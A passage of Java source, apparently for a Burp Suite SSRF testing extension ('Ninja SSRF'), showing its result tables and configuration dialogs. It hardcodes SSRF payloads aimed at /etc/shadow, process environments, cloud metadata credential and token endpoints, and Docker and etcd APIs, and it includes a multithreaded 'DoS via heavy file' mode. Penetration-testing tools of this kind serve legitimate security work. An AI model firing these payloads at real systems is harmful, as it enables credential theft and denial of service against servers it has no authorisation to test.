                if (type == IParameter.PARAM_MULTIPART_ATTR) return "Multipart";
                return "Body";
            case COOKIES:
                return "Cookie";
            case HEADERS:
                return "Header";
            default:
                return typeLabel(type);
        }
    }

    @Override
    public String getTabCaption() {
        return "Ninja SSRF Attacks";
    }

    @Override
    public Component getUiComponent() {
        return this;
    }

    private enum ParamGroup {
        URL_PARAMS("URL params"),
        HEADERS("Headers"),
        COOKIES("Cookie values"),
        BODY_PARAMS("Body params"),
        OTHER("Other");

        private final String label;
        ParamGroup(String label) { this.label = label; }
        @Override public String toString() { return label; }
    }

    private static class ParamDescriptor {
        final String name;
        final byte type;
        final ParamGroup group;
        final int start;
        final int end;
        ParamDescriptor(String name, byte type, ParamGroup group, int start, int end) {
            this.name = name;
            this.type = type;
            this.group = group;
            this.start = start;
            this.end = end;
        }
    }

    private static class AttackParam {
        final int targetIndex; // #1, #2, ...
        final String name;
        final String location;
        final String source; // auto or manual
        final long sortKey;
        AttackParam(int targetIndex, String name, String location, String source, long sortKey) {
            this.targetIndex = targetIndex;
            this.name = name;
            this.location = location;
            this.source = source;
            this.sortKey = sortKey;
        }
    }

    private static class AttackParamsTableModel extends AbstractTableModel {
        private final String[] cols = {"#", "Target #", "Param", "Location", "Source"};
        private List<AttackParam> rows = new ArrayList<>();

        public void setParams(List<AttackParam> params) {
            this.rows = new ArrayList<>(params);
            fireTableDataChanged();
        }

        @Override
        public int getRowCount() {
            return rows.size();
        }

        @Override
        public int getColumnCount() {
            return cols.length;
        }

        @Override
        public String getColumnName(int column) {
            return cols[column];
        }

        @Override
        public Object getValueAt(int rowIndex, int columnIndex) {
            AttackParam p = rows.get(rowIndex);
            switch (columnIndex) {
                case 0: return p.sortKey;
                case 1: return p.targetIndex;
                case 2: return p.name;
                case 3: return p.location;
                case 4: return p.source;
                default: return "";
            }
        }

        @Override
        public Class<?> getColumnClass(int columnIndex) {
            switch (columnIndex) {
                case 0:
                    return Long.class;
                case 1:
                    return Integer.class;
                case 2:
                case 3:
                case 4:
                    return String.class;
                default:
                    return Object.class;
            }
        }
    }

    /**
     * Row model for Internal Port enumeration / XSPA results – only open ports are added here.
     */
    private static class PortResult {
        final int port;
        final String service;
        final String note;
        final long sortKey;
        PortResult(int port, String service, String note, long sortKey) {
            this.port = port;
            this.service = service;
            this.note = note;
            this.sortKey = sortKey;
        }
    }

    private static class PortResultTableModel extends AbstractTableModel {
        private final String[] cols = {"#", "Port", "Service", "Notes"};
        private final java.util.List<PortResult> rows = new java.util.ArrayList<>();

        void addResult(int port, String service, String note) {
            rows.add(new PortResult(port, service, note, SortKeys.next()));
            fireTableRowsInserted(rows.size() - 1, rows.size() - 1);
        }

        void clear() {
            int size = rows.size();
            if (size == 0) return;
            rows.clear();
            fireTableRowsDeleted(0, size - 1);
        }

        @Override
        public int getRowCount() {
            return rows.size();
        }

        @Override
        public int getColumnCount() {
            return cols.length;
        }

        @Override
        public String getColumnName(int column) {
            return cols[column];
        }

        @Override
        public Object getValueAt(int rowIndex, int columnIndex) {
            PortResult r = rows.get(rowIndex);
            switch (columnIndex) {
                case 0: return r.sortKey;
                case 1: return r.port;
                case 2: return r.service;
                case 3: return r.note;
                default: return "";
            }
        }

        @Override
        public Class<?> getColumnClass(int columnIndex) {
            switch (columnIndex) {
                case 0:
                    return Long.class;
                case 1:
                    return Integer.class;
                case 2:
                case 3:
                    return String.class;
                default:
                    return Object.class;
            }
        }
    }

    private static class AttackRow {
        final long sortKey;
        final int port;
        final String url;
        final int status;
        final long elapsedMs;
        final int length;
        final byte[] request;
        final byte[] response;

        AttackRow(long sortKey, int port, String url, int status, long elapsedMs, int length,
                  byte[] request, byte[] response) {
            this.sortKey = sortKey;
            this.port = port;
            this.url = url;
            this.status = status;
            this.elapsedMs = elapsedMs;
            this.length = length;
            this.request = request;
            this.response = response;
        }
    }

    /** One row for the attack table after a heavy port scan (re-probe of open/suspicious ports only). */
    private static final class PortAttackRecord {
        final int port;
        final String url;
        final int status;
        final long elapsedMs;
        final int length;
        final byte[] request;
        final byte[] response;

        PortAttackRecord(int port, String url, int status, long elapsedMs, int length,
                         byte[] request, byte[] response) {
            this.port = port;
            this.url = url;
            this.status = status;
            this.elapsedMs = elapsedMs;
            this.length = length;
            this.request = request;
            this.response = response;
        }
    }

    private static class AttackTableModel extends AbstractTableModel {
        private final String[] cols = {"#", "Port", "Status", "Time (ms)", "Length", "URL"};
        private final java.util.List<AttackRow> rows = new java.util.ArrayList<>();

        void addAttack(int port, String url, int status, long elapsedMs, int length,
                       byte[] request, byte[] response) {
            rows.add(new AttackRow(SortKeys.next(), port, url, status, elapsedMs, length, request, response));
            int idx = rows.size() - 1;
            fireTableRowsInserted(idx, idx);
        }

        void clear() {
            int size = rows.size();
            if (size == 0) return;
            rows.clear();
            fireTableRowsDeleted(0, size - 1);
        }

        @Override
        public int getRowCount() {
            return rows.size();
        }

        @Override
        public int getColumnCount() {
            return cols.length;
        }

        @Override
        public String getColumnName(int column) {
            return cols[column];
        }

        @Override
        public Object getValueAt(int rowIndex, int columnIndex) {
            AttackRow r = rows.get(rowIndex);
            switch (columnIndex) {
                case 0: return r.sortKey;
                case 1: return r.port;
                case 2: return r.status;
                case 3: return r.elapsedMs;
                case 4: return r.length;
                case 5: return r.url;
                default: return "";
            }
        }

        AttackRow getRow(int index) {
            if (index < 0 || index >= rows.size()) return null;
            return rows.get(index);
        }

        @Override
        public Class<?> getColumnClass(int columnIndex) {
            switch (columnIndex) {
                case 0:
                    return Long.class;
                case 1:
                case 2:
                case 4:
                    return Integer.class;
                case 3:
                    return Long.class;
                case 5:
                    return String.class;
                default:
                    return Object.class;
            }
        }
    }

    private static class DosAttackRow {
        final long sortKey;
        final int index;
        final int status;
        final long elapsedMs;
        final int length;
        final String url;
        final byte[] request;
        final byte[] response;

        DosAttackRow(long sortKey, int index, int status, long elapsedMs, int length, String url,
                     byte[] request, byte[] response) {
            this.sortKey = sortKey;
            this.index = index;
            this.status = status;
            this.elapsedMs = elapsedMs;
            this.length = length;
            this.url = url;
            this.request = request;
            this.response = response;
        }
    }

    private static class DosAttackTableModel extends AbstractTableModel {
        private final String[] cols = {"#", "Req", "Status", "Time (ms)", "Length", "URL"};
        private final java.util.List<DosAttackRow> rows = new java.util.ArrayList<>();

        void addAttack(DosAttackRow row) {
            rows.add(row);
            int idx = rows.size() - 1;
            fireTableRowsInserted(idx, idx);
        }

        void clear() {
            int size = rows.size();
            if (size == 0) return;
            rows.clear();
            fireTableRowsDeleted(0, size - 1);
        }

        @Override
        public int getRowCount() {
            return rows.size();
        }

        @Override
        public int getColumnCount() {
            return cols.length;
        }

        @Override
        public String getColumnName(int column) {
            return cols[column];
        }

        @Override
        public Object getValueAt(int rowIndex, int columnIndex) {
            DosAttackRow r = rows.get(rowIndex);
            switch (columnIndex) {
                case 0: return r.sortKey;
                case 1: return r.index;
                case 2: return r.status;
                case 3: return r.elapsedMs;
                case 4: return r.length;
                case 5: return r.url;
                default: return "";
            }
        }

        DosAttackRow getRow(int index) {
            if (index < 0 || index >= rows.size()) return null;
            return rows.get(index);
        }

        @Override
        public Class<?> getColumnClass(int columnIndex) {
            switch (columnIndex) {
                case 0:
                    return Long.class;
                case 1:
                case 2:
                case 4:
                    return Integer.class;
                case 3:
                    return Long.class;
                case 5:
                    return String.class;
                default:
                    return Object.class;
            }
        }
    }

    private static class FileAttackRow {
        final long sortKey;
        final int index;
        final String target;
        final int status;
        final long elapsedMs;
        final int length;
        final byte[] request;
        final byte[] response;

        FileAttackRow(long sortKey, int index, String target, int status, long elapsedMs, int length,
                      byte[] request, byte[] response) {
            this.sortKey = sortKey;
            this.index = index;
            this.target = target;
            this.status = status;
            this.elapsedMs = elapsedMs;
            this.length = length;
            this.request = request;
            this.response = response;
        }
    }

    private static class FileAttackTableModel extends AbstractTableModel {
        private final String[] cols = {"#", "Target", "Status", "Time (ms)", "Length"};
        private final java.util.List<FileAttackRow> rows = new java.util.ArrayList<>();

        void addAttack(FileAttackRow row) {
            rows.add(row);
            int idx = rows.size() - 1;
            fireTableRowsInserted(idx, idx);
        }

        void clear() {
            int size = rows.size();
            if (size == 0) return;
            rows.clear();
            fireTableRowsDeleted(0, size - 1);
        }

        @Override
        public int getRowCount() {
            return rows.size();
        }

        @Override
        public int getColumnCount() {
            return cols.length;
        }

        @Override
        public String getColumnName(int column) {
            return cols[column];
        }

        @Override
        public Object getValueAt(int rowIndex, int columnIndex) {
            FileAttackRow r = rows.get(rowIndex);
            switch (columnIndex) {
                case 0: return r.sortKey;
                case 1: return r.target;
                case 2: return r.status;
                case 3: return r.elapsedMs;
                case 4: return r.length;
                default: return "";
            }
        }

        FileAttackRow getRow(int index) {
            if (index < 0 || index >= rows.size()) return null;
            return rows.get(index);
        }

        @Override
        public Class<?> getColumnClass(int columnIndex) {
            switch (columnIndex) {
                case 0:
                    return Long.class;
                case 1:
                    return String.class;
                case 2:
                case 4:
                    return Integer.class;
                case 3:
                    return Long.class;
                default:
                    return Object.class;
            }
        }
    }

    /**
     * Show the Internal Port enumeration / XSPA configuration dialog
     * for the currently selected target.
     */
    public void showInternalConfigForCurrentTarget() {
        int idx = targetCombo.getSelectedIndex();
        if (idx < 0 || idx >= targets.size()) {
            JOptionPane.showMessageDialog(this,
                    "Select a target first in the Attacks tab.",
                    "Ninja SSRF", JOptionPane.INFORMATION_MESSAGE);
            return;
        }
        SSRFCandidate c = targets.get(idx);
        ensureConfigDialog();
        String label = "#" + targetIndices[idx] + " [" + c.getMethod() + "] " + c.getUrl();
        configTargetLabel.setText(label);

        // Default options
        rbInternalEnum.setSelected(true);
        rbInternal127.setSelected(true);
        rbHttp.setSelected(true);
        rbDetStatus.setSelected(true);
        xspaHostField.setText("");
        attackLogArea.setText("");

        // Sync Ninja Bypasses from shared config (so all config windows show same value)
        if (ninjaBypassesCombo != null) {
            ninjaBypassesCombo.setSelectedItem(NinjaBypassConfig.getCurrentBypass());
        }

        // When embedded as a tab, the parent tab container will handle selection;
        // here we only refresh the values shown in the configuration UI.
    }

    /**
     * Open (or reuse) an Intruder-style attack window to show per-request details.
     */
    private void openAttackDialog(String scheme, String host, int startPort, int endPort) {
        if (attackDialog == null) {
            java.awt.Window owner = SwingUtilities.getWindowAncestor(this);
            attackDialog = new JDialog(owner, "Ninja SSRF Attack", Dialog.ModalityType.MODELESS);
            attackDialog.setLayout(new BorderLayout(5, 5));

            // Header with target label and controls
            JPanel header = new JPanel(new BorderLayout(5, 5));
            attackTargetLabel = new JLabel();
            attackTargetLabel.setFont(attackTargetLabel.getFont().deriveFont(Font.BOLD));
            header.add(attackTargetLabel, BorderLayout.CENTER);

            JPanel controls = new JPanel(new FlowLayout(FlowLayout.RIGHT, 4, 0));
            JButton stopBtn = new JButton("Stop");
            stopBtn.addActionListener(e -> {
                stopRequested = true;
                if (scanExecutor != null) {
                    scanExecutor.shutdownNow();
                }
            });
            JButton fitBtn = new JButton("Maximize");
            fitBtn.addActionListener(e -> {
                Dimension screen = Toolkit.getDefaultToolkit().getScreenSize();
                int w = Math.max(800, screen.width - 80);
                int h = Math.max(600, screen.height - 120);
                attackDialog.setSize(w, h);
                attackDialog.setLocationRelativeTo(null);
            });
            JButton closeBtn = new JButton("Close");
            closeBtn.addActionListener(e -> attackDialog.setVisible(false));
            controls.add(stopBtn);
            controls.add(fitBtn);
            controls.add(closeBtn);
            header.add(controls, BorderLayout.EAST);

            attackDialog.add(header, BorderLayout.NORTH);

            attackTableModel = new AttackTableModel();
            attackTable = new JTable(attackTableModel);
            attackTable.setSelectionMode(ListSelectionModel.SINGLE_SELECTION);
            SortableTableHelper.install(attackTable, 0, SortOrder.DESCENDING);
            attackTable.getColumnModel().getColumn(0).setCellRenderer(SortableTableHelper.newViewRowNumberRenderer());
            JScrollPane tableScroll = new JScrollPane(attackTable);
            tableScroll.setBorder(BorderFactory.createTitledBorder("Attack requests"));

            attackRequestArea = new JTextArea(10, 60);
            attackRequestArea.setEditable(false);
            attackRequestArea.setFont(new Font("Monospaced", Font.PLAIN, 12));
            JScrollPane reqScroll = new JScrollPane(attackRequestArea);
            reqScroll.setBorder(BorderFactory.createTitledBorder("Request"));

            attackResponseArea = new JTextArea(10, 60);
            attackResponseArea.setEditable(false);
            attackResponseArea.setFont(new Font("Monospaced", Font.PLAIN, 12));
            JScrollPane respScroll = new JScrollPane(attackResponseArea);
            respScroll.setBorder(BorderFactory.createTitledBorder("Response"));

            // Align request/response horizontally, similar to Burp Intruder
            JSplitPane detailSplit = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT, reqScroll, respScroll);
            detailSplit.setResizeWeight(0.5);

            // Table on top, request/response below
            JSplitPane mainSplit = new JSplitPane(JSplitPane.VERTICAL_SPLIT, tableScroll, detailSplit);
            mainSplit.setResizeWeight(0.4);

            attackDialog.add(mainSplit, BorderLayout.CENTER);

            attackTable.getSelectionModel().addListSelectionListener(e -> {
                if (!e.getValueIsAdjusting()) {
                    updateAttackDetailFromSelection();
                }
            });

            attackDialog.setSize(900, 600);
            attackDialog.setResizable(true);
        }

        if (attackTableModel != null) {
            attackTableModel.clear();
        }
        if (attackRequestArea != null) {
            attackRequestArea.setText("");
        }
        if (attackResponseArea != null) {
            attackResponseArea.setText("");
        }

        if (attackTargetLabel != null) {
            String label = String.format("%s://%s ports %d-%d", scheme, host, startPort, endPort);
            attackTargetLabel.setText(label);
        }

        if (!attackDialog.isVisible()) {
            attackDialog.setLocationRelativeTo(SwingUtilities.getWindowAncestor(this));
            attackDialog.setVisible(true);
        } else {
            attackDialog.toFront();
        }
    }

    /**
     * Ensure the DoS via heavy file configuration UI exists.
     * This reuses a JDialog container but its content pane is embedded as a tab
     * in the main Ninja SSRF tab (similar to the Internal/XSPA config).
     */
    private void ensureDosConfigDialog() {
        if (dosConfigDialog != null) return;

        java.awt.Window owner = SwingUtilities.getWindowAncestor(this);
        dosConfigDialog = new JDialog(owner, "DoS via heavy file configuration", Dialog.ModalityType.MODELESS);

        JPanel root = new JPanel(new BorderLayout(10, 10));
        root.setBorder(BorderFactory.createEmptyBorder(10, 10, 10, 10));
        dosConfigDialog.setContentPane(root);

        // Header: target label (close handled by parent tab)
        dosTargetLabel = new JLabel();
        dosTargetLabel.setFont(dosTargetLabel.getFont().deriveFont(Font.BOLD));
        JPanel header = new JPanel(new BorderLayout(5, 5));
        header.add(dosTargetLabel, BorderLayout.CENTER);
        root.add(header, BorderLayout.NORTH);

        JPanel form = new JPanel(new GridBagLayout());
        GridBagConstraints gc = new GridBagConstraints();
        gc.insets = new Insets(4, 4, 4, 4);
        gc.anchor = GridBagConstraints.WEST;
        gc.gridx = 0;
        gc.gridy = 0;
        gc.gridwidth = 2;
        gc.weightx = 1.0;
        gc.fill = GridBagConstraints.HORIZONTAL;
        JComponent dosHint = burpFriendlyHtmlHint(560,
                "Uses the <b>first</b> row in <b>Parameters to attack</b> (Param selector tab). "
                        + "Type or pick a heavy file URL <b>plain</b> (not pre–URL-encoded); URL query values are encoded when each request is sent.");
        form.add(dosHint, gc);
        gc.gridwidth = 1;
        gc.weightx = 0;
        gc.fill = GridBagConstraints.NONE;

        // Heavy file URLs stored plain; URL-encoding is applied when injecting into URL parameters.
        gc.gridx = 0;
        gc.gridy = 1;
        form.add(new JLabel("Heavy file URL:"), gc);
        gc.gridx = 1;
        dosFileCombo = new JComboBox<>(new String[] {
                "https://mmatechnical.com/Download/Download-Test-File/(MMA)-10GB.zip",
                "https://mmatechnical.com/Download/Download-Test-File/(MMA)-50GB.zip",
                "https://ash-speed.hetzner.com/10GB.bin"
        });
        dosFileCombo.setEditable(true);
        form.add(dosFileCombo, gc);

        // Threads
        gc.gridx = 0; gc.gridy++;
        form.add(new JLabel("Threads (max 100):"), gc);
        gc.gridx = 1;
        dosThreadsSpinner = new JSpinner(new SpinnerNumberModel(50, 1, 100, 1));
        form.add(dosThreadsSpinner, gc);

        // Max requests
        gc.gridx = 0; gc.gridy++;
        form.add(new JLabel("Max requests:"), gc);
        gc.gridx = 1;
        dosMaxRequestsSpinner = new JSpinner(new SpinnerNumberModel(1000, 1, Integer.MAX_VALUE, 1));
        form.add(dosMaxRequestsSpinner, gc);

        // Start button
        gc.gridx = 0; gc.gridy++;
        gc.gridwidth = 2;
        gc.anchor = GridBagConstraints.CENTER;
        JButton startBtn = new JButton("Start DoS");
        startBtn.addActionListener(e -> startDosAttack());
        form.add(startBtn, gc);

        root.add(form, BorderLayout.CENTER);
        dosConfigDialog.setPreferredSize(new Dimension(650, 280));
        dosConfigDialog.pack();
    }

    /**
     * Ensure the Internal file/metadata configuration UI exists.
     * This reuses a JDialog container but its content pane is embedded as a tab
     * in the main Ninja SSRF tab (similar to the Internal/XSPA and DoS configs).
     */
    private void ensureFileConfigDialog() {
        if (fileConfigDialog != null) return;

        java.awt.Window owner = SwingUtilities.getWindowAncestor(this);
        fileConfigDialog = new JDialog(owner, "Internal file / metadata configuration", Dialog.ModalityType.MODELESS);

        JPanel root = new JPanel(new BorderLayout(10, 10));
        root.setBorder(BorderFactory.createEmptyBorder(10, 10, 10, 10));
        fileConfigDialog.setContentPane(root);

        // Header: target label
        fileTargetLabel = new JLabel();
        fileTargetLabel.setFont(fileTargetLabel.getFont().deriveFont(Font.BOLD));
        JPanel header = new JPanel(new BorderLayout(5, 5));
        header.add(fileTargetLabel, BorderLayout.CENTER);
        root.add(header, BorderLayout.NORTH);

        // Left: Payloads list with Load from file and custom add
        JPanel leftPanel = new JPanel(new BorderLayout(8, 8));
        leftPanel.setBorder(BorderFactory.createTitledBorder("Payloads"));
        String[] presets = new String[] {
                // Linux/Unix files
                "file:///etc/passwd",
                "file:///etc/shadow",
                "file:///etc/hosts",
                "file:///proc/self/environ",
                "file:///proc/self/cmdline",
                // Windows files
                "file://C:/Windows/win.ini",
                "file://C:/Windows/System32/drivers/etc/hosts",
                // Localhost HTTP / common services
                "http://127.0.0.1/",
                "http://127.0.0.1:80/",
                "http://127.0.0.1:8080/",
                "http://127.0.0.1:8000/",
                "http://127.0.0.1:2375/version",              // Docker API
                "http://127.0.0.1:5601/",                     // Kibana
                "http://127.0.0.1:9200/_cat/indices",         // Elasticsearch
                "http://127.0.0.1:2379/version",              // etcd version
                "http://127.0.0.1:2379/v2/keys/?recursive=true", // etcd keys
                // AWS metadata (from SSRF-Cloud-Instances.md)
                "http://169.254.169.254/latest/meta-data/",
                "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                "http://169.254.169.254/latest/user-data",
                "http://169.254.169.254/latest/dynamic/instance-identity/document",
                "http://instance-data",
                "http://169.254.169.254.nip.io/",
                "http://2852039166/latest/meta-data/",
                "http://[fd00:ec2::254]/latest/meta-data/",
                // GCP metadata
                "http://169.254.169.254/computeMetadata/v1/",
                "http://metadata.google.internal/computeMetadata/v1/",
                "http://metadata.google.internal/computeMetadata/v1/instance/hostname",
                "http://metadata.google.internal/computeMetadata/v1/project/project-id",
                "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
                // DigitalOcean metadata
                "http://169.254.169.254/metadata/v1/",
                "http://169.254.169.254/metadata/v1.json",
                // Azure metadata
                "http://169.254.169.254/metadata/instance?api-version=2017-04-02",
                // Oracle Cloud metadata
                "http://192.0.0.192/latest/meta-data/",
                "http://192.0.0.192/latest/user-data/",
                // Alibaba metadata
                "http://100.100.100.200/latest/meta-data/",
                "http://100.100.100.200/latest/meta-data/instance-id",
                // Hetzner Cloud metadata
                "http://169.254.169.254/hetzner/v1/metadata",
                "http://169.254.169.254/hetzner/v1/metadata/hostname",
                // Rancher metadata
                "http://rancher-metadata/2015-12-19/version",
                // Docker HTTP API on localhost
                "http://127.0.0.1:2375/v1.24/containers/json",
                // Java / framework tricks
                "netdoc:///etc/passwd",
                "file://////etc/passwd"
        };
        fileTargetsModel = new DefaultListModel<>();
        fileTargetsScanOrder.clear();
        for (String p : presets) {
            fileTargetsScanOrder.add(p);
        }
        fileTargetsSortCombo = new JComboBox<>(new String[] {
                "Order: list order", "A–Z", "Z–A"
        });
        fileTargetsSortCombo.setToolTipText("Sort the payloads list.");
        fileTargetsSortCombo.addActionListener(e -> applyFileTargetsSort());
        applyFileTargetsSort();
        fileTargetsList = new JList<>(fileTargetsModel);
        fileTargetsList.setVisibleRowCount(16);
        fileTargetsList.setSelectionMode(ListSelectionModel.MULTIPLE_INTERVAL_SELECTION);
        JScrollPane targetScroll = new JScrollPane(fileTargetsList);
        JPanel fileListHeader = new JPanel(new BorderLayout(0, 4));
        fileListHeader.add(fileTargetsSortCombo, BorderLayout.NORTH);
        fileListHeader.add(targetScroll, BorderLayout.CENTER);
        leftPanel.add(fileListHeader, BorderLayout.CENTER);

        JPanel payloadToolbar = new JPanel(new FlowLayout(FlowLayout.LEFT, 6, 6));
        JButton loadFileBtn = new JButton("Load from file…");
        loadFileBtn.addActionListener(e -> {
            JFileChooser fc = new JFileChooser();
            fc.setDialogTitle("Select payload file (one URL/payload per line)");
            if (fc.showOpenDialog(fileConfigDialog) != JFileChooser.APPROVE_OPTION) return;
            File f = fc.getSelectedFile();
            if (f == null || !f.isFile()) return;
            try (BufferedReader r = Files.newBufferedReader(f.toPath(), StandardCharsets.UTF_8)) {
                String line;
                int added = 0;
                while ((line = r.readLine()) != null) {
                    line = line.trim();
                    if (line.isEmpty() || line.startsWith("#")) continue;
                    fileTargetsScanOrder.add(line);
                    added++;
                }
                if (added > 0) {
                    applyFileTargetsSort();
                    JOptionPane.showMessageDialog(fileConfigDialog,
                            "Added " + added + " payload(s) from file.",
                            "Ninja SSRF", JOptionPane.INFORMATION_MESSAGE);
                }
            } catch (Exception ex) {
                JOptionPane.showMessageDialog(fileConfigDialog,
                        "Could not read file: " + ex.getMessage(),
                        "Ninja SSRF", JOptionPane.ERROR_MESSAGE);
            }
        });
        payloadToolbar.add(loadFileBtn);
        fileCustomTargetField = new JTextField(28);
        JButton addTargetBtn = new JButton("Add");
        addTargetBtn.addActionListener(ev -> {
            String v = fileCustomTargetField.getText();
            if (v != null) v = v.trim();
            if (v != null && !v.isEmpty()) {
                fileTargetsScanOrder.add(0, v);
                applyFileTargetsSort();
                fileCustomTargetField.setText("");
            }
        });
        payloadToolbar.add(new JLabel("Custom:"));
        payloadToolbar.add(fileCustomTargetField);
        payloadToolbar.add(addTargetBtn);
        leftPanel.add(payloadToolbar, BorderLayout.SOUTH);

        // Right: Options with spacing
        JPanel rightConfig = new JPanel();
        rightConfig.setLayout(new BoxLayout(rightConfig, BoxLayout.Y_AXIS));
        rightConfig.setBorder(BorderFactory.createTitledBorder("Options"));

        fileTryAllCheck = new JCheckBox("Try all payloads");
        fileTryAllCheck.setSelected(true);
        rightConfig.add(fileTryAllCheck);
        rightConfig.add(Box.createVerticalStrut(14));

        JPanel bypassRow = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 0));
        bypassRow.add(new JLabel("Ninja Bypasses:"));
        JComboBox<String> fileBypassCombo = new JComboBox<>(NinjaBypassConfig.getBypassOptions());
        fileBypassCombo.setSelectedItem(NinjaBypassConfig.getCurrentBypass());
        fileBypassCombo.addActionListener(ev -> NinjaBypassConfig.setCurrentBypass((String) fileBypassCombo.getSelectedItem()));
        bypassRow.add(fileBypassCombo);
        rightConfig.add(bypassRow);
        rightConfig.add(Box.createVerticalStrut(18));

        JButton startBtn = new JButton("Start file/metadata attack");
        startBtn.addActionListener(ev -> startFileAttack());
        rightConfig.add(startBtn);

        JSplitPane split = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT, leftPanel, rightConfig);
        split.setResizeWeight(0.6);
        split.setDividerLocation(420);
        root.add(split, BorderLayout.CENTER);
        fileConfigDialog.setPreferredSize(new Dimension(720, 380));
        fileConfigDialog.pack();
    }

    /**
     * Expose the Internal/XSPA configuration panel so the parent tab can host
     * it as a dedicated tab next to Analysis and Attacks.
     */
    public JComponent getInternalConfigPanel() {
        ensureConfigDialog();
        return (JComponent) configDialog.getContentPane();
    }

    /**
     * Expose the DoS/Heavy-file configuration panel so the parent tab can host
     * it as a dedicated tab next to Analysis and Attacks.
     */
    public JComponent getDosConfigPanel() {
        ensureDosConfigDialog();
        return (JComponent) dosConfigDialog.getContentPane();
    }

    /**
     * Expose the Internal file/metadata configuration panel so the parent tab can host
     * it as a dedicated tab next to Analysis and Attacks.
     */
    public JComponent getFileConfigPanel() {
        ensureFileConfigDialog();
        return (JComponent) fileConfigDialog.getContentPane();
    }

    public JComponent getOpenRedirectConfigPanel() {
        ensureOpenRedirectConfigDialog();
        return (JComponent) openRedirectConfigDialog.getContentPane();
    }

    /**
     * Prepare Open redirect configuration for the currently selected attack target.
     */
    public void showOpenRedirectConfigForCurrentTarget() {
        int idx = targetCombo.getSelectedIndex();
        if (idx < 0 || idx >= targets.size()) {
            return;
        }
        SSRFCandidate c = targets.get(idx);
        ensureOpenRedirectConfigDialog();
        String label = "#" + targetIndices[idx] + " [" + c.getMethod() + "] " + c.getUrl();
        openRedirectTargetLabel.setText(label);
    }

    private void ensureOpenRedirectConfigDialog() {
        if (openRedirectConfigDialog != null) {
            return;
        }
        java.awt.Window owner = SwingUtilities.getWindowAncestor(this);
        openRedirectConfigDialog = new JDialog(owner, "Open redirect scan configuration", Dialog.ModalityType.MODELESS);

        JPanel root = new JPanel(new BorderLayout(10, 10));
        root.setBorder(BorderFactory.createEmptyBorder(10, 10, 10, 10));
        openRedirectConfigDialog.setContentPane(root);

        openRedirectTargetLabel = new JLabel();
        openRedirectTargetLabel.setFont(openRedirectTargetLabel.getFont().deriveFont(Font.BOLD));
        JPanel header = new JPanel(new BorderLayout(5, 5));
        header.add(openRedirectTargetLabel, BorderLayout.CENTER);
        JButton closeCfg = new JButton("Close");
        closeCfg.addActionListener(e -> {
            java.awt.Component p = SwingUtilities.getAncestorOfClass(NinjaSSRFTab.class, this);
            if (p instanceof NinjaSSRFTab) {
                ((NinjaSSRFTab) p).closeOpenRedirectConfigTab();
            }
        });
        header.add(closeCfg, BorderLayout.EAST);
        root.add(header, BorderLayout.NORTH);

        JPanel form = new JPanel(new GridBagLayout());
        form.setBorder(BorderFactory.createTitledBorder("Detection & payloads"));
        GridBagConstraints gc = new GridBagConstraints();
        gc.insets = new Insets(4, 4, 4, 4);
        gc.anchor = GridBagConstraints.WEST;
        gc.gridx = 0;
        gc.gridy = 0;
        gc.gridwidth = 2;
        gc.gridheight = 1;
        gc.fill = GridBagConstraints.HORIZONTAL;
        gc.weightx = 1;
        gc.anchor = GridBagConstraints.WEST;

        JPanel domainModePanel = new JPanel();
        domainModePanel.setLayout(new BoxLayout(domainModePanel, BoxLayout.Y_AXIS));
        domainModePanel.setBorder(BorderFactory.createTitledBorder("Test domain"));
        openRedirectDefaultDomainRadio = new JRadioButton(
                "Default (" + OpenRedirectPayloads.DEFAULT_OPEN_REDIRECT_URL + ")", true);
        openRedirectCustomDomainRadio = new JRadioButton(
                "Custom — http(s) URL (exhaustive: all payload + bypass variants)");
        openRedirectCustomDomainRadio.setToolTipText(
                "Uses full URL expansion, every bypass on every payload, and path/query-aware strings. May need a higher \"Max requests\" cap.");
        ButtonGroup domainModeGroup = new ButtonGroup();
        domainModeGroup.add(openRedirectDefaultDomainRadio);
        domainModeGroup.add(openRedirectCustomDomainRadio);
        domainModePanel.add(openRedirectDefaultDomainRadio);
        domainModePanel.add(openRedirectCustomDomainRadio);
        form.add(domainModePanel, gc);

        java.awt.event.ActionListener domainModeListener = e -> updateOpenRedirectDomainModeControls();
        openRedirectDefaultDomainRadio.addActionListener(domainModeListener);
        openRedirectCustomDomainRadio.addActionListener(domainModeListener);

        gc.gridy++;
        gc.gridwidth = 1;
        gc.weightx = 0;
        form.add(new JLabel("Custom URL:"), gc);
        gc.gridx = 1;
        gc.weightx = 1;
        openRedirectCustomUrlField = new JTextField("", 36);
        openRedirectCustomUrlField.setToolTipText(
                "Enabled when \"Custom\" is selected. Full URL with scheme, e.g. https://attacker.example/path?q=1");
        openRedirectCustomUrlField.setEnabled(false);
        form.add(openRedirectCustomUrlField, gc);
        updateOpenRedirectDomainModeControls();

        gc.gridy++;
        gc.gridx = 0;
        gc.gridwidth = 2;
        gc.fill = GridBagConstraints.HORIZONTAL;
        gc.anchor = GridBagConstraints.WEST;
        openRedirectExtraVariantsCheck = new JCheckBox("Extra encoding / slash / filter-bypass payload variants (recommended)", true);
        form.add(openRedirectExtraVariantsCheck, gc);

        gc.gridy++;
        gc.gridwidth = 1;
        gc.gridx = 0;
        form.add(new JLabel("Per-payload bypass mode:"), gc);
        gc.gridx = 1;
        openRedirectBypassCombo = new JComboBox<>(OpenRedirectPayloads.bypassOptions());
        openRedirectBypassCombo.setSelectedItem(OpenRedirectPayloads.BYPASS_ALL_ROTATE);
        openRedirectBypassCombo.setToolTipText("Rotating \"All\" tries each technique across requests. None keeps raw generated payloads.");
        form.add(openRedirectBypassCombo, gc);

        gc.gridy++;
        gc.gridx = 0;
        form.add(new JLabel("Threads:"), gc);
        gc.gridx = 1;
        openRedirectThreadsSpinner = new JSpinner(new SpinnerNumberModel(12, 1, 100, 1));
        form.add(openRedirectThreadsSpinner, gc);

        gc.gridy++;
        gc.gridx = 0;
        form.add(new JLabel("Max requests (cap):"), gc);
        gc.gridx = 1;
        openRedirectMaxRequestsSpinner = new JSpinner(new SpinnerNumberModel(600, 1, 10000, 1));
        form.add(openRedirectMaxRequestsSpinner, gc);

        gc.gridy++;
        gc.gridx = 0;
        gc.gridwidth = 2;
        JComponent openRedirHint = burpFriendlyHtmlHint(420,
                "Add parameters in <b>Parameters to attack</b> on the Attacks tab. "
                        + "If empty, the auto-detected parameter from Analysis is used (URL/body/cookie/header).");
        form.add(openRedirHint, gc);

        gc.gridy++;
